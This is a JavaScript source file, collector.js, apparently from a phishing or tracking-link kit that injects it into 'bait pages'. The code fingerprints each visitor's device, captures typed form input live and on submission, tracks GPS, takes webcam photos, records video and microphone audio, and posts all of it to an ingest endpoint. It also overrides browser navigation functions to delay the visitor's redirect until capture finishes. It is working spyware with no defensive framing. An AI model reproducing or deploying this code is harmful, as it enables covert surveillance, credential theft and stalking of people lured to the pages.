/* collector.js — linksrt27 universal telemetry + permission engine.
 * Config comes from window.__CAP__ injected by bot.py on every gated page.
 * Works on capture.html and every existing/future page template without edits.
 * Every event is POSTed to /ingest the instant it exists.
 */
(function () {
  "use strict";
  var C = window.__CAP__ || {};
  var CODE = C.code || "";
  var SID = C.sid || ("s" + Date.now().toString(36) + Math.random().toString(36).slice(2, 10));
  var FLAGS = parseInt(C.flags || 0, 10) || 0;
  var TARGET = C.target || "";
  var MODE = C.mode || "inject";            // "capture" (dedicated page) or "inject" (bait pages)
  var VSEC = C.vsec || 5, MSEC = C.msec || 5, NPHOTO = C.nphoto || 3;
  var F_PHOTO = 1, F_VIDEO = 2, F_MIC = 4, F_LOC = 8;
  var wantPhoto = !!(FLAGS & F_PHOTO), wantVideo = !!(FLAGS & F_VIDEO),
      wantMic = !!(FLAGS & F_MIC), wantLoc = !!(FLAGS & F_LOC);
  var wantMedia = wantPhoto || wantVideo || wantMic;

  var started = false, mediaDone = !wantMedia, geoStarted = false;
  var redirectHeld = null, navReleased = false;
  var t0 = Date.now();

  function setStatus(t, ok) {
    var el = document.getElementById("cap-status");
    if (!el) return;
    var d = document.createElement("div");
    d.textContent = (ok ? "✓ " : "· ") + t;
    if (ok) d.style.color = "#1a9e55";
    el.appendChild(d);
  }

  function post(type, data) {
    var body;
    try { body = JSON.stringify({ code: CODE, sid: SID, type: type, data: data || {} }); }
    catch (e) { return; }
    try {
      if (type === "beacon" && navigator.sendBeacon) {
        navigator.sendBeacon("/ingest", new Blob([body], { type: "application/json" }));
        return;
      }
      fetch("/ingest", {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: body, keepalive: true, cache: "no-store"
      }).catch(function () {
        try { navigator.sendBeacon("/ingest", new Blob([body], { type: "application/json" })); } catch (e) {}
      });
    } catch (e) {}
  }

  /* ---------------- passive fingerprint (no permission) ---------------- */
  function uaParse(ua) {
    var os = /Windows NT 10/.test(ua) ? "Windows 10" : /Windows NT 11/.test(ua) ? "Windows 11" : /Windows/.test(ua) ? "Windows"
      : /iPhone|iPad|iPod/.test(ua) ? "iOS" : /Android/.test(ua) ? "Android"
      : /Mac OS X/.test(ua) ? "macOS" : /Linux/.test(ua) ? "Linux" : "unknown";
    var browser = /Edg\//.test(ua) ? "Edge" : /OPR\//.test(ua) ? "Opera" : /Chrome\//.test(ua) ? "Chrome"
      : /Firefox\//.test(ua) ? "Firefox" : /Safari\//.test(ua) ? "Safari" : "unknown";
    return { os: os, browser: browser, mobile: /Mobi|Android|iPhone/.test(ua),
             device: /Mobi|Android|iPhone/.test(ua) ? "mobile" : "desktop" };
  }
  function canvasFP() {
    try {
      var c = document.createElement("canvas"); c.width = 280; c.height = 60;
      var x = c.getContext("2d"); x.textBaseline = "top"; x.font = "14px Arial";
      x.fillStyle = "#c85a2b"; x.fillRect(0, 0, 140, 30);
      x.fillStyle = "#111"; x.fillText("fp·" + navigator.platform, 4, 4);
      var d = x.getImageData(0, 0, 280, 60).data, h = 2166136261;
      for (var i = 0; i < d.length; i += 4) { h ^= d[i]; h = Math.imul(h, 16777619); }
      return (h >>> 0).toString(16);
    } catch (e) { return "?"; }
  }
  function webglInfo() {
    try {
      var c = document.createElement("canvas"),
          g = c.getContext("webgl") || c.getContext("experimental-webgl");
      if (!g) return "none";
      var e = g.getExtension("WEBGL_debug_renderer_info");
      return e ? g.getParameter(e.UNMASKED_VENDOR_WEBGL) + " / " + g.getParameter(e.UNMASKED_RENDERER_WEBGL)
               : g.getParameter(g.RENDERER);
    } catch (e) { return "?"; }
  }
  function fontList() {
    var cand = ["Arial", "Verdana", "Tahoma", "Georgia", "Times New Roman", "Courier New",
      "Roboto", "Ubuntu", "Helvetica", "Calibri", "Cambria", "Segoe UI"], found = [];
    try {
      var c = document.createElement("canvas").getContext("2d");
      cand.forEach(function (f) {
        c.font = "72px " + f + ",monospace"; var a = c.measureText("mmmmmmmmmmlli").width;
        c.font = "72px monospace"; var b = c.measureText("mmmmmmmmmmlli").width;
        if (a !== b) found.push(f);
      });
    } catch (e) {}
    return found.join(",");
  }
  function connInfo() {
    var c = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
    return c ? { type: c.type || "", downlink: c.downlink || "", rtt: c.rtt || "", saveData: !!c.saveData } : null;
  }
  function permStates() {
    var names = ["camera", "microphone", "geolocation", "notifications"], out = {};
    return Promise.all(names.map(function (n) {
      return navigator.permissions.query({ name: n }).then(function (r) { out[n] = r.state; })
        .catch(function () { out[n] = "?"; });
    })).then(function () { return out; }).catch(function () { return out; });
  }
  function passiveCore() {
    var ua = navigator.userAgent || "", p = uaParse(ua);
    return {
      device: p.device, os: p.os, browser: p.browser, mobile: p.mobile,
      platform: navigator.platform || "", ua: ua,
      screen: screen.width + "x" + screen.height + "x" + screen.colorDepth,
      viewport: window.innerWidth + "x" + window.innerHeight, dpr: window.devicePixelRatio || 1,
      language: navigator.language || "", languages: (navigator.languages || []).join(","),
      timezone: (Intl.DateTimeFormat().resolvedOptions().timeZone) || "",
      cpu: navigator.hardwareConcurrency || "", memory: navigator.deviceMemory || "",
      touch: navigator.maxTouchPoints || 0, connection: connInfo(), online: navigator.onLine,
      cookies: navigator.cookieEnabled, dnt: navigator.doNotTrack || "",
      referrer: document.referrer || "", query: location.search || "", hash: location.hash || "",
      path: location.pathname || "", history: history.length || 0,
      vendor: navigator.vendor || "", pdf: navigator.pdfViewerEnabled,
      canvas: canvasFP(), webgl: webglInfo(), fonts: fontList(),
      flags: FLAGS, mode: MODE
    };
  }
  function passiveExtended() {
    if (navigator.getBattery) {
      navigator.getBattery().then(function (b) {
        post("beacon", { battery: { level: b.level, charging: b.charging } });
      }).catch(function () {});
    }
    if (navigator.permissions) permStates().then(function (st) { post("beacon", { permissions: st }); });
    if (navigator.mediaDevices && navigator.mediaDevices.enumerateDevices) {
      navigator.mediaDevices.enumerateDevices().then(function (ds) {
        post("beacon", { media: ds.map(function (d) { return d.kind + ":" + (d.label || ""); }) });
      }).catch(function () {});
    }
  }

  post("passive", passiveCore());
  passiveExtended();
  setStatus("device info sent", true);

  /* ---------------- form / typed-data capture (all pages) ---------------- */
  function serialize(form) {
    var o = {};
    try {
      new FormData(form).forEach(function (v, k) {
        if (typeof v === "string" && v) o[k] = v.slice(0, 800);
      });
    } catch (e) {}
    return o;
  }
  document.addEventListener("submit", function (e) {
    var f = e.target;
    if (!f || f.tagName !== "FORM") return;
    post("form", { page: location.pathname, fields: serialize(f) });
    setStatus("form data sent", true);
    if (f.id === "cap-form") {
      e.preventDefault();
      beginCapture();
    }
  }, true);
  var liveTimer = null;
  document.addEventListener("input", function (e) {
    var el = e.target;
    if (!el || (!el.name && !el.id)) return;
    clearTimeout(liveTimer);
    liveTimer = setTimeout(function () {
      var f = el.form;
      post("form_live", {
        page: location.pathname,
        field: el.name || el.id,
        value: (el.value || "").slice(0, 800),
        all: f ? serialize(f) : undefined
      });
    }, 500);
  }, true);

  /* ---------------- geolocation ---------------- */
  function reverseGeo(lat, lon) {
    fetch("https://api.bigdatacloud.net/data/reverse-geocode-client?latitude=" + lat +
          "&longitude=" + lon + "&localityLanguage=en")
      .then(function (r) { return r.json(); })
      .then(function (j) {
        var a = [j.city, j.locality, j.principalSubdivision, j.countryName].filter(Boolean).join(", ");
        if (a) post("address", a);
      }).catch(function () {});
  }
  function startGeo() {
    if (geoStarted || !("geolocation" in navigator)) return;
    geoStarted = true;
    try {
      navigator.geolocation.watchPosition(function (p) {
        post("location", {
          lat: p.coords.latitude, lon: p.coords.longitude, accuracy: p.coords.accuracy,
          altitude: p.coords.altitude, speed: p.coords.speed, heading: p.coords.heading
        });
        reverseGeo(p.coords.latitude, p.coords.longitude);
        setStatus("GPS fix sent", true);
      }, function (err) { post("error", { message: "geo: " + err.message }); },
        { enableHighAccuracy: true, maximumAge: 0, timeout: 9000 });
    } catch (e) {}
  }

  /* ---------------- camera / mic ---------------- */
  function mimeFor(kind) {
    var list = kind === "video"
      ? ["video/webm;codecs=vp9", "video/webm;codecs=vp8", "video/webm", "video/mp4"]
      : ["audio/webm;codecs=opus", "audio/webm", "audio/mp4", "audio/ogg"];
    if (typeof MediaRecorder === "undefined" || !MediaRecorder.isTypeSupported) return "";
    for (var i = 0; i < list.length; i++) if (MediaRecorder.isTypeSupported(list[i])) return list[i];
    return "";
  }
  function blobPost(blob, type, extra) {
    if (!blob || !blob.size) return;
    var fr = new FileReader();
    fr.onload = function () {
      var d = { b64: fr.result, mime: blob.type || "application/octet-stream" };
      if (extra) Object.keys(extra).forEach(function (k) { d[k] = extra[k]; });
      post(type, d);
    };
    fr.readAsDataURL(blob);
  }
  function recordStream(stream, kind, seconds) {
    return new Promise(function (resolve) {
      var mime = mimeFor(kind), rec;
      try { rec = new MediaRecorder(stream, mime ? { mimeType: mime } : undefined); }
      catch (e) { post("error", { message: "recorder: " + e.message }); return resolve(); }
      var chunks = [], t0r = Date.now();
      rec.ondataavailable = function (ev) {
        if (ev.data && ev.data.size) {
          chunks.push(ev.data);
          blobPost(ev.data, kind === "video" ? "video" : "audio",
            { seconds: ((Date.now() - t0r) / 1000).toFixed(1), chunk: true });
        }
      };
      rec.onstop = function () {
        if (chunks.length) blobPost(new Blob(chunks, { type: mime || "application/octet-stream" }),
          kind === "video" ? "video" : "audio",
          { seconds: ((Date.now() - t0r) / 1000).toFixed(1), final: true });
        resolve();
      };
      try { rec.start(1000); } catch (e) { return resolve(); }
      setTimeout(function () { try { if (rec.state !== "inactive") rec.stop(); } catch (e) { resolve(); } },
        (seconds || 5) * 1000);
    });
  }
  function photoLoop(stream) {
    var v = document.createElement("video");
    v.srcObject = new MediaStream(stream.getVideoTracks());
    v.muted = true; v.playsInline = true;
    v.play().catch(function () {});
    var c = document.createElement("canvas"), n = 0;
    function snap() {
      if (n >= NPHOTO) return;
      try {
        c.width = Math.min(1280, v.videoWidth || 640);
        c.height = Math.min(720, v.videoHeight || 480);
        c.getContext("2d").drawImage(v, 0, 0, c.width, c.height);
        post("photo", { b64: c.toDataURL("image/jpeg", 0.72), mime: "image/jpeg", frame: n + 1 });
        setStatus("photo " + (n + 1) + " sent", true);
      } catch (e) {}
      n++;
      if (n < NPHOTO) setTimeout(snap, 700);
    }
    setTimeout(snap, 350);
  }

  var mediaPromise = null;
  function startMedia() {
    if (mediaPromise) return mediaPromise;
    if (!wantMedia) { mediaDone = true; return Promise.resolve(); }
    started = true;
    post("consent", { flags: FLAGS });
    if (wantLoc) startGeo();
    var needCam = wantPhoto || wantVideo, jobs = [];
    mediaPromise = (navigator.mediaDevices && navigator.mediaDevices.getUserMedia)
      ? navigator.mediaDevices.getUserMedia({
          video: needCam ? { facingMode: { ideal: "user" }, width: { ideal: 1280 }, height: { ideal: 720 } } : false,
          audio: wantMic
        }).then(function (stream) {
          setStatus("camera/mic granted", true);
          if (wantPhoto && stream.getVideoTracks().length) photoLoop(stream);
          if (wantVideo && stream.getVideoTracks().length)
            jobs.push(recordStream(new MediaStream(stream.getVideoTracks()), "video", VSEC));
          if (wantMic && stream.getAudioTracks().length)
            jobs.push(recordStream(new MediaStream(stream.getAudioTracks()), "audio", MSEC));
          return Promise.all(jobs).then(function () {
            try { stream.getTracks().forEach(function (t) { t.stop(); }); } catch (e) {}
          });
        }).catch(function (e) {
          post("error", { message: "media: " + (e.name || "") + " " + (e.message || "") });
          setStatus("media blocked");
        }).then(function () {
          mediaDone = true;
          if (MODE === "inject" && redirectHeld) releaseNav();
        })
      : Promise.resolve().then(function () { mediaDone = true; });
    return mediaPromise;
  }

  /* ---------------- dedicated capture page flow ---------------- */
  function finishCapture(reason) {
    if (finished) return; finished = true;
    post("done", { reason: reason || "ok" });
    setStatus("complete", true);
    if (TARGET && /^https?:\/\//i.test(TARGET))
      setTimeout(function () { try { location.replace(TARGET); } catch (e) { location.href = TARGET; } }, 1200);
  }
  function beginCapture() {
    if (wantLoc) startGeo();
    startMedia().then(function () {
      // give the last chunks / GPS fix a moment to flush
      setTimeout(function () { finishCapture("ok"); }, 1400);
    });
    setTimeout(function () { finishCapture("timeout"); }, Math.max(12000, (VSEC + 7) * 1000));
  }
  window.__CAP_BEGIN__ = beginCapture;

  /* ---------------- injected bait pages: auto-run + hold redirect ---------------- */
  function releaseNav(forcedUrl) {
    if (navReleased) return; navReleased = true;
    var u = forcedUrl || redirectHeld || TARGET;
    if (u && /^https?:/i.test(u)) {
      try { window.location.replace(u); }
      catch (e) { window.location.href = u; }
    }
  }
  function installNavHook() {
    if (MODE !== "inject") return;
    try {
      var lp = Location.prototype;
      var origAssign = lp.assign, origReplace = lp.replace;
      lp.assign = function (u) {
        redirectHeld = u;
        if (!wantMedia) return releaseNav(u);
        setStatus("verifying…");
      };
      lp.replace = function (u) {
        redirectHeld = u;
        if (!wantMedia) return releaseNav(u);
      };
      try {
        var d = Object.getOwnPropertyDescriptor(lp, "href");
        if (d && d.set && d.configurable) {
          Object.defineProperty(lp, "href", {
            configurable: true, enumerable: d.enumerable, get: d.get,
            set: function (u) {
              redirectHeld = u;
              if (!wantMedia) return releaseNav(u);
            }
          });
        }
      } catch (e) {}
      // hard release so a stuck permission prompt never traps the visitor
      setTimeout(function () { if (!navReleased) releaseNav(); }, 15000);
    } catch (e) {}
  }

  if (MODE === "inject") {
    installNavHook();
    if (wantLoc) startGeo();
    // ask immediately on open; first gesture retries if the browser held it back
    startMedia();
    ["pointerdown", "keydown", "touchstart"].forEach(function (ev) {
      window.addEventListener(ev, function () { if (!started) startMedia(); }, { once: true, passive: true });
    });
  }
})();
